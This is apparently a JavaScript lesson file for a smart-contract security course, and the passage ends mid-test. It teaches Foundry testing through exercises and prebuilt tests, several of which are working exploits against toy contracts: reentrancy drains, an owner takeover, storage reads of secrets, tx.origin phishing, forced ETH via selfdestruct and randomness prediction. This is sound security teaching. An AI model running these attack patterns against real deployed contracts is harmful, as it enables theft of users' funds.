/* Foundry coverage: one new test-writing question per level, a ready-to-run Foundry test for many lessons,
   and a cheat sheet for the Roadmap tab. Loaded after more.js and before checks.js. */

const FORGE_IMPORT = 'import "forge-std/Test.sol";\n\n';

const FMORE = [
  /* ---------- LEVEL 1 ---------- */
  {
    id: "1.10", lv: 1, type: "code", title: "Your very first Foundry test", sec: null,
    prompt: "Write `CounterTest` for the `Counter` below: a `setUp` that creates a fresh counter, a test that calls `increment()` once and checks `count` is 1, and a test that calls it twice and checks `count` is 2.",
    concept: "Foundry tests are Solidity contracts that inherit `Test` from forge-std. `setUp()` runs before every test, so each test starts from a fresh state. Any `public` function whose name starts with `test` is run. `assertEq(actual, expected)` fails the test when the two differ.",
    steps: [
      "Declare the contract under test as a variable: `Counter counter;`.",
      "Write `function setUp() public` and assign `counter = new Counter();`.",
      "Write a `test...` function that calls `counter.increment();` once, then `assertEq(counter.count(), 1);`.",
      "Write a second `test...` function that calls `counter.increment();` twice, then `assertEq(counter.count(), 2);`.",
    ],
    starter: HEAD + FORGE_IMPORT + String.raw`contract Counter {
    uint256 public count;

    function increment() external {
        count += 1;
    }
}

contract CounterTest is Test {
    Counter counter;

    // setUp(): create a new Counter (runs before every test)
    // test_Increment(): increment once, then assertEq(counter.count(), 1)
    // test_IncrementTwice(): increment twice, then assertEq(counter.count(), 2)

}`,
    solution: HEAD + FORGE_IMPORT + String.raw`contract Counter {
    uint256 public count;

    function increment() external {
        count += 1;
    }
}

contract CounterTest is Test {
    Counter counter;

    function setUp() public {
        counter = new Counter();
    }

    function test_Increment() public {
        counter.increment();
        assertEq(counter.count(), 1);
    }

    function test_IncrementTwice() public {
        counter.increment();
        counter.increment();
        assertEq(counter.count(), 2);
    }
}`,
    explain: "Each test gets its own fresh `Counter` because `setUp()` runs again before every test function. That is why the second test sees 2 and not 3.",
    why: ["`assertEq` takes the actual value first and the expected value second. When it fails, Foundry prints both, which is how you spot what went wrong.", "Tests are plain Solidity, so you call your contract exactly the way another contract would. That makes it easy to reproduce bugs and attacks later."],
    best: ["Test one behavior per function and name it for the behavior (`test_Increment`).", "Keep `setUp()` small. Put shared state there and nothing else.", "Run `forge test -vvv` to see stack traces for failures.", "Run a single test with `forge test --match-test test_IncrementTwice`.", "Write the test before the fix whenever you can. A test that fails first proves it can catch the bug."],
    hints: ["The test contract is declared `is Test`, which is already done for you.", "`setUp()` must be `public` and should assign `counter = new Counter();`.", "Call `counter.increment()` as many times as the test name says, then compare with `assertEq`."],
  },

  /* ---------- LEVEL 2 ---------- */
  {
    id: "2.11", lv: 2, type: "code", title: "Warp time and expect an event", sec: null,
    prompt: "Test the `Escrow` below. `setUp` deploys it funded with 1 ether for `payee`. One test proves `release()` reverts with `TooEarly` right away. Another warps forward one day, expects the `Released(payee, 1 ether)` event, calls `release()`, and checks the payee received 1 ether.",
    concept: "`vm.warp(timestamp)` jumps `block.timestamp` forward so you can test time locks without waiting. `vm.expectEmit(...)` tells Foundry the next call must emit a specific event. You write the event you expect with `emit`, then make the call.",
    steps: [
      "In `setUp`, deploy with value: `escrow = new Escrow{value: 1 ether}(payee);`.",
      "Revert test: `vm.expectRevert(Escrow.TooEarly.selector);` then `escrow.release();`.",
      "Success test: `vm.warp(block.timestamp + 1 days);` to pass the release time.",
      "Then `vm.expectEmit(true, false, false, true);` (check the indexed `payee` topic and the data) and `emit Escrow.Released(payee, 1 ether);`.",
      "Call `escrow.release();` and finish with `assertEq(payee.balance, 1 ether);`.",
    ],
    starter: HEAD + FORGE_IMPORT + String.raw`contract Escrow {
    address public immutable payee;
    uint256 public immutable releaseTime;

    error TooEarly();
    event Released(address indexed payee, uint256 amount);

    constructor(address _payee) payable {
        payee = _payee;
        releaseTime = block.timestamp + 1 days;
    }

    function release() external {
        if (block.timestamp < releaseTime) revert TooEarly();
        uint256 amount = address(this).balance;
        emit Released(payee, amount);
        (bool ok, ) = payee.call{value: amount}("");
        require(ok, "send failed");
    }
}

contract EscrowTest is Test {
    Escrow escrow;
    address payee = makeAddr("payee");

    // setUp(): deploy the escrow with 1 ether for payee
    // test_RevertWhen_TooEarly(): expect TooEarly, then call release()
    // test_ReleaseAfterOneDay(): warp 1 day, expect the Released event, call release(), check the payee's balance

}`,
    solution: HEAD + FORGE_IMPORT + String.raw`contract Escrow {
    address public immutable payee;
    uint256 public immutable releaseTime;

    error TooEarly();
    event Released(address indexed payee, uint256 amount);

    constructor(address _payee) payable {
        payee = _payee;
        releaseTime = block.timestamp + 1 days;
    }

    function release() external {
        if (block.timestamp < releaseTime) revert TooEarly();
        uint256 amount = address(this).balance;
        emit Released(payee, amount);
        (bool ok, ) = payee.call{value: amount}("");
        require(ok, "send failed");
    }
}

contract EscrowTest is Test {
    Escrow escrow;
    address payee = makeAddr("payee");

    function setUp() public {
        escrow = new Escrow{value: 1 ether}(payee);
    }

    function test_RevertWhen_TooEarly() public {
        vm.expectRevert(Escrow.TooEarly.selector);
        escrow.release();
    }

    function test_ReleaseAfterOneDay() public {
        vm.warp(block.timestamp + 1 days);
        vm.expectEmit(true, false, false, true);
        emit Escrow.Released(payee, 1 ether);
        escrow.release();
        assertEq(payee.balance, 1 ether);
    }
}`,
    explain: "Two tests cover both sides of the time lock: it refuses before the release time and pays out after it. `expectEmit` proves the event fired with the right values.",
    why: ["`expectEmit(true, false, false, true)` means: check topic 1 (the indexed `payee`), skip topics 2 and 3, and check the data (`amount`). The event signature topic is always checked.", "Order matters: `vm.expectEmit` first, then the `emit` that shows what you expect, then the real call. Putting the call first makes the test check nothing."],
    best: ["Test both sides of every time boundary: just before and just after.", "Use `vm.warp` for timestamps and `vm.roll` for block numbers.", "Always assert events that off-chain systems depend on.", "Give test addresses names with `makeAddr` so traces are readable."],
    hints: ["Deploy with value like this: `new Escrow{value: 1 ether}(payee)`.", "Before the call that should revert, use `vm.expectRevert(Escrow.TooEarly.selector)`.", "For the event: `vm.expectEmit(...)`, then `emit Escrow.Released(payee, 1 ether)`, then `escrow.release()`."],
  },

  /* ---------- LEVEL 3 ---------- */
  {
    id: "3.14", lv: 3, type: "code", title: "Two users and an allowance", sec: null,
    prompt: "Test the `MiniToken` below (it mints 1000 tokens to the holder you give it). `setUp` deploys it with `alice` as the holder. Test 1: alice approves bob for 100, bob moves 60 of her tokens, then bob's balance is 60 and the remaining allowance is 40. Test 2: alice approves bob for 50 and bob tries to move 51, which must revert with Solidity's arithmetic panic.",
    concept: "`vm.prank(addr)` makes the very next call come from `addr`, so one test contract can play several users. `makeAddr(\"name\")` creates labeled addresses. To expect a Solidity panic (like an arithmetic underflow) use `vm.expectRevert(stdError.arithmeticError)`.",
    steps: [
      "In `setUp`, `token = new MiniToken(alice);`.",
      "Test 1: `vm.prank(alice); token.approve(bob, 100);` then `vm.prank(bob); token.transferFrom(alice, bob, 60);`.",
      "Assert `token.balanceOf(bob)` is 60 and `token.allowance(alice, bob)` is 40.",
      "Test 2: alice approves bob for 50 (with `vm.prank(alice)`). Then `vm.prank(bob);`.",
      "Set `vm.expectRevert(stdError.arithmeticError);` and call `token.transferFrom(alice, bob, 51);`.",
    ],
    starter: HEAD + FORGE_IMPORT + String.raw`contract MiniToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address holder) {
        balanceOf[holder] = 1000;
    }

    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        return true;
    }

    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        allowance[from][msg.sender] -= value;
        balanceOf[from] -= value;
        balanceOf[to] += value;
        return true;
    }
}

contract MiniTokenTest is Test {
    MiniToken token;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    // setUp(): deploy the token with alice as the holder
    // test_SpenderMovesApprovedTokens(): approve 100, move 60, check balance 60 and allowance 40
    // test_RevertWhen_OverAllowance(): approve 50, try to move 51, expect the arithmetic panic

}`,
    solution: HEAD + FORGE_IMPORT + String.raw`contract MiniToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address holder) {
        balanceOf[holder] = 1000;
    }

    function approve(address spender, uint256 value) external returns (bool) {
        allowance[msg.sender][spender] = value;
        return true;
    }

    function transferFrom(address from, address to, uint256 value) external returns (bool) {
        allowance[from][msg.sender] -= value;
        balanceOf[from] -= value;
        balanceOf[to] += value;
        return true;
    }
}

contract MiniTokenTest is Test {
    MiniToken token;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        token = new MiniToken(alice);
    }

    function test_SpenderMovesApprovedTokens() public {
        vm.prank(alice);
        token.approve(bob, 100);

        vm.prank(bob);
        token.transferFrom(alice, bob, 60);

        assertEq(token.balanceOf(bob), 60);
        assertEq(token.allowance(alice, bob), 40);
    }

    function test_RevertWhen_OverAllowance() public {
        vm.prank(alice);
        token.approve(bob, 50);

        vm.prank(bob);
        vm.expectRevert(stdError.arithmeticError);
        token.transferFrom(alice, bob, 51);
    }
}`,
    explain: "`vm.prank` lets one test play alice and bob. The second test proves the allowance is really enforced: spending more than approved underflows and reverts.",
    why: ["`vm.prank` only affects the next call. Each `approve` and each `transferFrom` needs its own prank (or use `vm.startPrank` and `vm.stopPrank` around several calls).", "A checked-arithmetic underflow is a Panic(0x11). `stdError.arithmeticError` is the encoded revert data Foundry compares against.", "This token has no custom error for a missing allowance. A production token should, because a clear error beats a bare panic for users and integrators."],
    best: ["Name your actors with `makeAddr` instead of using raw numbers.", "Test the success path and the failure path of every permission.", "Prefer `vm.startPrank` when one actor makes several calls in a row.", "Assert both sides of a transfer: the receiver's balance and the remaining allowance."],
    hints: ["`vm.prank(alice)` right before the call that alice makes.", "bob must call `transferFrom`, so prank bob before it.", "`vm.expectRevert(stdError.arithmeticError)` goes right before the call that should revert."],
  },

  /* ---------- LEVEL 4 ---------- */
  {
    id: "4.13", lv: 4, type: "code", title: "A handler for invariant tests", sec: null,
    prompt: "Random calls to a raw contract mostly revert. Write the `PoolHandler`'s `deposit(uint96 amount)`: bound the amount between 1 ether and 100 ether, fund the handler with it, deposit it into the pool, and add it to `ghostDeposited`. Then in `setUp` register only the handler with `targetContract`, and write an invariant that `pool.totalDeposits()` always equals `handler.ghostDeposited()`.",
    concept: "A handler is a wrapper contract the fuzzer calls instead of your protocol. It shapes inputs into valid ones (`bound`), sets up the callers and funds, and tracks expected totals in ghost variables. The invariant then compares the contract's real state with the ghost state.",
    steps: [
      "In `deposit`, clamp the input: `uint256 amt = bound(amount, 1 ether, 100 ether);`.",
      "Fund the handler: `vm.deal(address(this), amt);`, then `pool.deposit{value: amt}();`.",
      "Track it: `ghostDeposited += amt;`.",
      "In `setUp`: create the pool, create `handler = new PoolHandler(pool);`, then `targetContract(address(handler));`.",
      "Write `invariant_DepositsMatchGhost()` that asserts `pool.totalDeposits()` equals `handler.ghostDeposited()`.",
    ],
    starter: HEAD + FORGE_IMPORT + String.raw`contract Pool {
    uint256 public totalDeposits;
    mapping(address => uint256) public deposits;

    function deposit() external payable {
        deposits[msg.sender] += msg.value;
        totalDeposits += msg.value;
    }
}

contract PoolHandler is Test {
    Pool public pool;
    uint256 public ghostDeposited;   // running total of every deposit the handler made

    constructor(Pool _pool) {
        pool = _pool;
    }

    // deposit(uint96 amount): bound it to 1 ether..100 ether, vm.deal it to this handler,
    // deposit it into the pool, and add it to ghostDeposited

}

contract PoolHandlerTest is Test {
    Pool pool;
    PoolHandler handler;

    // setUp(): deploy the pool and the handler, register ONLY the handler with targetContract
    // invariant_DepositsMatchGhost(): pool.totalDeposits() must equal handler.ghostDeposited()

}`,
    solution: HEAD + FORGE_IMPORT + String.raw`contract Pool {
    uint256 public totalDeposits;
    mapping(address => uint256) public deposits;

    function deposit() external payable {
        deposits[msg.sender] += msg.value;
        totalDeposits += msg.value;
    }
}

contract PoolHandler is Test {
    Pool public pool;
    uint256 public ghostDeposited;

    constructor(Pool _pool) {
        pool = _pool;
    }

    function deposit(uint96 amount) external {
        uint256 amt = bound(amount, 1 ether, 100 ether);
        vm.deal(address(this), amt);
        pool.deposit{value: amt}();
        ghostDeposited += amt;
    }
}

contract PoolHandlerTest is Test {
    Pool pool;
    PoolHandler handler;

    function setUp() public {
        pool = new Pool();
        handler = new PoolHandler(pool);
        targetContract(address(handler));
    }

    function invariant_DepositsMatchGhost() public view {
        assertEq(pool.totalDeposits(), handler.ghostDeposited());
    }
}`,
    explain: "The fuzzer now calls only `handler.deposit`, always with a valid amount, and the invariant checks the pool's books against the handler's independent tally after every call sequence.",
    why: ["Without a handler most random calls revert (wrong amounts, no funds), so the run explores nothing. A handler turns noise into meaningful sequences.", "A ghost variable is your independent record of what should have happened. If the contract's accounting ever disagrees with the ghost, you found a bug.", "`targetContract(address(handler))` limits the fuzzer to the handler. If you also registered the pool, it would call the pool directly with random invalid inputs."],
    best: ["Make one handler function per user action (deposit, withdraw, transfer), each bounding its inputs.", "Use `vm.startPrank` with several actors in handlers so multi-user bugs appear.", "Track ghost variables for totals you can compute independently.", "Set `runs` and `depth` in `foundry.toml` and raise them in CI.", "Check `fail_on_revert = false` (the default) so legitimate reverts do not fail the run."],
    hints: ["`bound(x, min, max)` is available because the handler inherits `Test`.", "The handler needs ETH before depositing: `vm.deal(address(this), amt)`.", "Register only the handler: `targetContract(address(handler))`."],
  },

  /* ---------- LEVEL 5 ---------- */
  {
    id: "5.14", lv: 5, type: "code", title: "Prove the exploit with a test", sec: "Reentrancy",
    prompt: "Turn the exploit into a regression test. `setUp` deploys the bank and the attacker, and the victim deposits 10 ether. In the test, give this contract 1 ether, call `attacker.attack{value: 1 ether}()`, then assert the bank is empty and the attacker holds 11 ether.",
    concept: "Auditors prove a bug with a failing test that shows the loss. A proof-of-concept test sets up the victims, plays the attacker, and asserts the impact in plain numbers. Kept in the repo after the fix, the same test becomes a regression test that fails if the bug ever returns.",
    steps: [
      "In `setUp`: `bank = new Bank();` and `attacker = new Attacker(IBank(address(bank)));`.",
      "Fund and deposit as the victim: `vm.deal(victim, 10 ether);`, `vm.prank(victim);`, `bank.deposit{value: 10 ether}();`.",
      "In the test: `vm.deal(address(this), 1 ether);` so this contract can pay for the attack.",
      "Call `attacker.attack{value: 1 ether}();`.",
      "Assert `address(bank).balance` is 0 and `address(attacker).balance` is `11 ether`.",
    ],
    starter: HEAD + FORGE_IMPORT + String.raw`interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

// The vulnerable target (the call happens before the balance is zeroed)
contract Bank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "nothing to withdraw");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}

contract Attacker {
    IBank public immutable bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value) {
            bank.withdraw();
        }
    }
}

contract BankExploitTest is Test {
    Bank bank;
    Attacker attacker;
    address victim = makeAddr("victim");

    // setUp(): deploy the bank and the attacker, then the victim deposits 10 ether
    // test_ReentrancyDrainsTheBank(): give this contract 1 ether, attack with 1 ether,
    //   then assert the bank holds 0 and the attacker holds 11 ether

}`,
    solution: HEAD + FORGE_IMPORT + String.raw`interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

// The vulnerable target (the call happens before the balance is zeroed)
contract Bank {
    mapping(address => uint256) public balances;

    function deposit() external payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() external {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "nothing to withdraw");
        (bool ok, ) = msg.sender.call{value: bal}("");
        require(ok, "send failed");
        balances[msg.sender] = 0;
    }
}

contract Attacker {
    IBank public immutable bank;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= msg.value) {
            bank.withdraw();
        }
    }
}

contract BankExploitTest is Test {
    Bank bank;
    Attacker attacker;
    address victim = makeAddr("victim");

    function setUp() public {
        bank = new Bank();
        attacker = new Attacker(IBank(address(bank)));

        vm.deal(victim, 10 ether);
        vm.prank(victim);
        bank.deposit{value: 10 ether}();
    }

    function test_ReentrancyDrainsTheBank() public {
        vm.deal(address(this), 1 ether);
        attacker.attack{value: 1 ether}();

        assertEq(address(bank).balance, 0);
        assertEq(address(attacker).balance, 11 ether);
    }
}`,
    explain: "The attacker put in 1 ether and took out 11: its own deposit plus the victim's 10. The test pins that loss down in numbers, so the bug is undeniable and any future fix can be verified against it.",
    why: ["The recursion works because `withdraw` sends ETH before it zeroes the balance, so every re-entry still sees the attacker's full balance.", "After you fix the bank (zero the balance before the call, or add `nonReentrant`), this exact test should fail. Flip the assertions to expect that the attack cannot drain the victim and keep it as a regression test.", "Run it with `forge test --match-test test_ReentrancyDrainsTheBank -vvvv` and read the trace to watch the nested `withdraw` calls."],
    best: ["Every finding in an audit report should come with a runnable test like this.", "Assert the impact in concrete numbers, not just 'it did not revert'.", "Keep exploit tests after the fix, inverted, as regression tests.", "Use `vm.label` on contracts so traces read as Bank and Attacker, not addresses.", "Run with `-vvvv` to include setup traces and every nested call."],
    real: "Immunefi, Code4rena and Sherlock all require a working proof of concept for High findings. A Foundry test is the standard format.",
    hints: ["`setUp` builds the world: bank, attacker, and the victim's 10 ether deposit.", "The victim needs ETH first (`vm.deal`) and must be the caller (`vm.prank`) when depositing.", "The test calls `attacker.attack{value: 1 ether}()` and then asserts both balances."],
  },
];

/* ---------- a ready-to-run Foundry test for many lessons ---------- */
/* base: which source the test is compiled against: "solution" (the reference solution), "code" (the buggy code shown in the question), "lines" (the buggy contract in the line-picker) */
const TESTS = {
  "1.2": { base: "code", note: "Proves the attack against the vulnerable vault from the question. After you fix `setOwner`, this test must fail, so keep it and flip the assertions.", code: String.raw`import "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol"; // the VULNERABLE version

contract VaultExploitTest is Test {
    Vault vault;
    address attacker = makeAddr("attacker");

    function setUp() public {
        vault = new Vault();
        vm.deal(address(vault), 10 ether);
    }

    function test_AttackerDrainsVault() public {
        vm.startPrank(attacker);
        vault.setOwner(attacker);   // anyone can become the owner
        vault.withdrawAll();
        vm.stopPrank();

        assertEq(attacker.balance, 10 ether);
        assertEq(address(vault).balance, 0);
    }
}` },
  "1.3": { base: "solution", note: "Negative tests are how you prove an access rule: a stranger must revert, the owner must still work.", code: String.raw`import "forge-std/Test.sol";
import {Vault} from "../src/Vault.sol";

contract VaultFixTest is Test {
    Vault vault;
    address attacker = makeAddr("attacker");

    receive() external payable {} // this test contract is the owner, so it receives the withdrawal

    function setUp() public {
        vault = new Vault();
        vm.deal(address(vault), 5 ether);
    }

    function test_RevertWhen_StrangerSetsOwner() public {
        vm.prank(attacker);
        vm.expectRevert("not owner");
        vault.setOwner(attacker);
    }

    function test_RevertWhen_StrangerWithdraws() public {
        vm.prank(attacker);
        vm.expectRevert("not owner");
        vault.withdrawAll();
    }

    function test_OwnerStillWorks() public {
        vault.withdrawAll();
        assertEq(address(vault).balance, 0);
    }
}` },
  "1.4": { base: "solution", note: "A first test with ETH: `vm.deal` funds the caller, `vm.prank` makes the call come from them.", code: String.raw`import "forge-std/Test.sol";
import {Piggy} from "../src/Piggy.sol";

contract PiggyTest is Test {
    Piggy piggy;
    address alice = makeAddr("alice");

    function setUp() public {
        piggy = new Piggy();
        vm.deal(alice, 3 ether);
    }

    function test_DepositCreditsTheSender() public {
        vm.prank(alice);
        piggy.deposit{value: 2 ether}();

        vm.prank(alice);
        assertEq(piggy.myBalance(), 2 ether);
        assertEq(piggy.balances(alice), 2 ether);
    }

    function testFuzz_DepositsAdd(uint96 a, uint96 b) public {
        vm.deal(alice, uint256(a) + uint256(b));
        vm.startPrank(alice);
        piggy.deposit{value: a}();
        piggy.deposit{value: b}();
        vm.stopPrank();
        assertEq(piggy.balances(alice), uint256(a) + uint256(b));
    }
}` },
  "1.5": { base: "code", note: "Panics are testable. `stdError.arithmeticError` is the encoded revert data for a checked overflow.", code: String.raw`import "forge-std/Test.sol";
import {Token} from "../src/Token.sol";

contract TokenOverflowTest is Test {
    Token token;

    function setUp() public {
        token = new Token(); // supply starts at 255, the max of a uint8
    }

    function test_RevertWhen_CheckedAdditionOverflows() public {
        vm.expectRevert(stdError.arithmeticError);
        token.addOne();
    }

    function test_UncheckedAdditionSilentlyWraps() public {
        token.addOneUnchecked();
        assertEq(uint256(token.supply()), 0);
    }
}` },
  "1.6": { base: "solution", note: "`vm.expectEmit` proves the event fired with the right data. The revert test proves the custom error.", code: String.raw`import "forge-std/Test.sol";
import {Guestbook} from "../src/Guestbook.sol";

contract GuestbookTest is Test {
    Guestbook book;
    address alice = makeAddr("alice");

    function setUp() public {
        book = new Guestbook();
    }

    function test_SignEmitsEvent() public {
        vm.expectEmit(true, false, false, true);
        emit Guestbook.Signed(alice, "hello");
        vm.prank(alice);
        book.sign("hello");
    }

    function test_RevertWhen_StrangerTransfersOwnership() public {
        vm.prank(alice);
        vm.expectRevert(Guestbook.NotOwner.selector);
        book.transferOwnership(alice);
    }

    function test_OwnerTransfersOwnership() public {
        book.transferOwnership(alice);
        assertEq(book.owner(), alice);
    }
}` },
  "1.8": { base: "code", note: "`vm.load` reads any storage slot, which is exactly what an attacker does with `eth_getStorageAt`. Slot 0 holds the first state variable.", code: String.raw`import "forge-std/Test.sol";
import {Game} from "../src/Game.sol";

contract GameTest is Test {
    Game game;
    address player = makeAddr("player");

    function setUp() public {
        game = new Game{value: 1 ether}(bytes32("hunter2"));
    }

    function test_PrivateStorageIsPublic() public {
        bytes32 leaked = vm.load(address(game), bytes32(uint256(0))); // slot 0 = secretWord
        assertEq(leaked, bytes32("hunter2"));

        vm.prank(player);
        game.guess(leaked);
        assertEq(player.balance, 1 ether);
    }
}` },
  "1.9": { base: "solution", note: "Fuzz the math: for any side, `area()` must equal side squared.", code: String.raw`import "forge-std/Test.sol";
import {Square} from "../src/Square.sol";

contract SquareTest is Test {
    function test_AreaOfFour() public {
        Square s = new Square(4);
        assertEq(s.area(), 16);
    }

    function testFuzz_AreaIsSideSquared(uint128 side) public {
        Square s = new Square(side);
        assertEq(s.area(), uint256(side) * uint256(side));
    }
}` },
  "2.1": { base: "solution", note: "Send plain ETH with a low-level call to prove `receive()` works.", code: String.raw`import "forge-std/Test.sol";
import {Treasury} from "../src/Treasury.sol";

contract TreasuryTest is Test {
    Treasury treasury;

    function setUp() public {
        treasury = new Treasury();
    }

    function test_OwnerIsTheDeployer() public {
        assertEq(treasury.owner(), address(this));
    }

    function test_AcceptsPlainEth() public {
        vm.deal(address(this), 1 ether);
        (bool ok, ) = address(treasury).call{value: 1 ether}("");
        assertTrue(ok);
        assertEq(treasury.balance(), 1 ether);
    }
}` },
  "2.2": { base: "code", note: "A complete exploit test: the attacker deposits 1 ether and leaves with the bank's whole 11. Run it with `-vvvv` to see the nested withdraw calls.", code: String.raw`import "forge-std/Test.sol";
import {Bank} from "../src/Bank.sol"; // the VULNERABLE bank

contract ReentrancyAttacker {
    Bank public bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= 1 ether) bank.withdraw();
    }
}

contract ReentrancyTest is Test {
    Bank bank;
    ReentrancyAttacker attacker;

    function setUp() public {
        bank = new Bank();
        attacker = new ReentrancyAttacker(bank);
        vm.deal(address(bank), 10 ether); // other users' money
    }

    function test_AttackerDrainsTheBank() public {
        vm.deal(address(this), 1 ether);
        attacker.attack{value: 1 ether}();

        assertEq(address(bank).balance, 0);
        assertEq(address(attacker).balance, 11 ether);
    }
}` },
  "2.3": { base: "solution", note: "The same attack against your fixed bank. The attacker's second `withdraw` now fails, so it only gets its own 1 ether back.", code: String.raw`import "forge-std/Test.sol";
import {Bank} from "../src/Bank.sol"; // the FIXED bank (checks-effects-interactions)

contract FixedBankAttacker {
    Bank public bank;

    constructor(Bank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        bank.deposit{value: msg.value}();
        bank.withdraw(msg.value);
    }

    receive() external payable {
        // try to re-enter, and swallow the revert so the first withdrawal can finish
        if (address(bank).balance >= 1 ether) {
            try bank.withdraw(1 ether) {} catch {}
        }
    }
}

contract FixedBankTest is Test {
    Bank bank;
    FixedBankAttacker attacker;

    function setUp() public {
        bank = new Bank();
        attacker = new FixedBankAttacker(bank);
        vm.deal(address(bank), 10 ether); // other users' money
    }

    function test_ReentrancyNoLongerDrainsTheBank() public {
        vm.deal(address(this), 1 ether);
        attacker.attack{value: 1 ether}();

        assertEq(address(attacker).balance, 1 ether);   // only its own deposit
        assertEq(address(bank).balance, 10 ether);      // the others are safe
    }
}` },
  "2.4": { base: "solution", note: "`vm.prank(sender, origin)` sets both `msg.sender` and `tx.origin`, which is how you simulate an owner tricked into calling a malicious contract.", code: String.raw`import "forge-std/Test.sol";
import {Wallet} from "../src/Wallet.sol"; // the FIXED wallet

contract Phisher {
    Wallet public wallet;
    address payable public thief;

    constructor(Wallet _wallet, address payable _thief) {
        wallet = _wallet;
        thief = _thief;
    }

    // looks harmless; the owner is tricked into calling it
    function claimPrize() external {
        wallet.transfer(thief, address(wallet).balance);
    }
}

contract WalletPhishingTest is Test {
    Wallet wallet;
    Phisher phisher;
    address thief = makeAddr("thief");

    function setUp() public {
        wallet = new Wallet(); // this test contract is the owner
        phisher = new Phisher(wallet, payable(thief));
        vm.deal(address(wallet), 5 ether);
    }

    function test_RevertWhen_OwnerIsTrickedIntoCallingPhisher() public {
        // msg.sender AND tx.origin are the owner, exactly like a real phishing click
        vm.prank(address(this), address(this));
        vm.expectRevert("not owner");
        phisher.claimPrize();

        assertEq(address(wallet).balance, 5 ether);
    }
}` },
  "2.5": { base: "solution", note: "Reads the stored struct back to prove `toggle` changed storage, not a memory copy.", code: String.raw`import "forge-std/Test.sol";
import {TodoList} from "../src/TodoList.sol";

contract TodoListTest is Test {
    TodoList list;

    function setUp() public {
        list = new TodoList();
    }

    function test_ToggleFlipsStoredValue() public {
        list.addTodo("write tests");

        (string memory text, bool done) = list.todos(0);
        assertEq(text, "write tests");
        assertFalse(done);

        list.toggle(0);
        (, done) = list.todos(0);
        assertTrue(done);

        list.toggle(0);
        (, done) = list.todos(0);
        assertFalse(done);
    }
}` },
  "2.6": { base: "code", note: "A recipient that rejects ETH shows the silent failure: `pay` does not revert, the user gets nothing, and the debt is erased. `vm.store` plants the debt directly in storage.", code: String.raw`import "forge-std/Test.sol";
import {Payout} from "../src/Payout.sol"; // the BUGGY version

contract Rejecter {
    // no receive() or fallback(): any ETH sent to it fails
}

contract PayoutTest is Test {
    Payout payout;

    function setUp() public {
        payout = new Payout();
    }

    function test_FailedSendLosesTheDebt() public {
        Rejecter r = new Rejecter();
        bytes32 slot = keccak256(abi.encode(address(r), uint256(0))); // owed[r] (the mapping sits at slot 0)
        vm.store(address(payout), slot, bytes32(uint256(1 ether)));
        vm.deal(address(payout), 1 ether);

        payout.pay(payable(address(r))); // does NOT revert

        assertEq(address(r).balance, 0);                              // the user got nothing
        assertEq(uint256(vm.load(address(payout), slot)), 0);         // and the debt is gone
    }
}` },
  "2.8": { base: "code", note: "A helper that `selfdestruct`s into the game force-feeds it ETH without running any game code.", code: String.raw`import "forge-std/Test.sol";
import {Game} from "../src/Game.sol";

contract Burner {
    constructor(address target) payable {
        selfdestruct(payable(target)); // sends all ETH to target, which cannot refuse it
    }
}

contract ForceFeedTest is Test {
    Game game;
    address alice = makeAddr("alice");

    function setUp() public {
        game = new Game();
        vm.deal(address(this), 7 ether);
        vm.deal(alice, 1 ether);
    }

    function test_ForcedEthBricksTheGame() public {
        new Burner{value: 7 ether}(address(game));

        vm.prank(alice);
        vm.expectRevert("game over");
        game.deposit{value: 1 ether}();   // the balance is already at the target, so every deposit fails
    }
}` },
  "2.9": { base: "solution", note: "`vm.warp` jumps time so you can test the week-long lock in milliseconds. Test just before and just after the boundary.", code: String.raw`import "forge-std/Test.sol";
import {TimeLock} from "../src/TimeLock.sol";

contract TimeLockTest is Test {
    TimeLock lock;

    receive() external payable {}

    function setUp() public {
        lock = new TimeLock();
        vm.deal(address(this), 1 ether);
        lock.deposit{value: 1 ether}();
    }

    function test_RevertWhen_WithdrawingEarly() public {
        uint256 unlockAt = lock.unlockTime(address(this));
        vm.warp(unlockAt - 1);
        vm.expectRevert(abi.encodeWithSelector(TimeLock.StillLocked.selector, unlockAt));
        lock.withdraw();
    }

    function test_WithdrawAfterOneWeek() public {
        vm.warp(block.timestamp + 1 weeks);
        lock.withdraw();
        assertEq(address(this).balance, 1 ether);
        assertEq(lock.balances(address(this)), 0);
    }

    function test_SecondDepositRestartsTheClock() public {
        vm.warp(block.timestamp + 6 days);
        vm.deal(address(this), 1 ether);
        lock.deposit{value: 1 ether}();
        vm.warp(block.timestamp + 2 days);   // 8 days since the first deposit, 2 since the second
        vm.expectRevert();
        lock.withdraw();
    }
}` },
  "3.3": { base: "code", note: "An attacker contract computes the 'random' number from the same inputs and only plays when it wins. `vm.warp` steps through timestamps until one wins.", code: String.raw`import "forge-std/Test.sol";
import {Lottery} from "../src/Lottery.sol";

contract LotteryAttacker {
    Lottery public lottery;

    constructor(Lottery _lottery) {
        lottery = _lottery;
    }

    function attack() external {
        uint256 r = uint256(
            keccak256(abi.encodePacked(block.timestamp, block.prevrandao, address(this)))
        ) % 10;
        if (r == 7) lottery.play{value: 1 ether}(); // only play rounds we already know we win
    }

    receive() external payable {}
}

contract LotteryTest is Test {
    Lottery lottery;
